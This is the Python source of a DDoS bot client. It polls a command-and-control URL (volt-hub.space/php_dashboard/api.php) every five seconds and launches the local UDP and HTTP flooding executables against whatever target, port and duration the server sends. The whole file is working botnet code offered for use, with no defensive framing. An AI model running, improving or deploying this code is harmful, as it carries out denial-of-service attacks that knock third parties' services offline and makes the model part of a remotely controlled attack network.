import requests
import time
import subprocess
import sys

# Replace with the actual URL to your api.php (e.g., http://localhost/api.php or your server IP)
API_URL = "http://volt-hub.space/php_dashboard/api.php"

def execute_command(command):
    print(f"Executing command: {command}")
    try:
        if command["type"] == "layer4":
            if command["method"] == "UDP":
                # Execute udp.go
                subprocess.run([".\\udp", command["target"], str(command["port"]), str(command["duration"])])
            else:
                print(f"Unknown Layer 4 method: {command["method"]}")
        elif command["type"] == "layer7":
            if command["method"] == "HTTP Flooder":
                # Execute http-flooder.go with flags
                # Ensure port defaults to 80 if not provided (though index.php should now provide it)
                port = command["port"] if command["port"] is not None else 80
                subprocess.run([
                    ".\\http-flooder", 
                    "-target", command["target"],
                    "-port", str(port),
                    "-duration", str(command["duration"])
                ])
            else:
                print(f"Unknown Layer 7 method: {command["method"]}")
        else:
            print(f"Unknown command type: {command["type"]}")
    except Exception as e:
        print(f"Error executing command: {e}")

def main():
    print(f"Bot started. Polling {API_URL} for commands...")
    while True:
        try:
            response = requests.get(API_URL)
            response.raise_for_status()  # Raise an exception for HTTP errors
            commands = response.json()

            if commands:
                print(f"Received {len(commands)} commands.")
                for command in commands:
                    execute_command(command)
            else:
                print("No commands received.")

        except requests.exceptions.RequestException as e:
            print(f"Error connecting to API: {e}")
        except ValueError as e:
            print(f"Error decoding JSON response: {e}")

        time.sleep(5)  # Poll every 5 seconds

if __name__ == "__main__":
    # Ensure the compiled Go executables are in the same directory as bot.py or in PATH
    main()
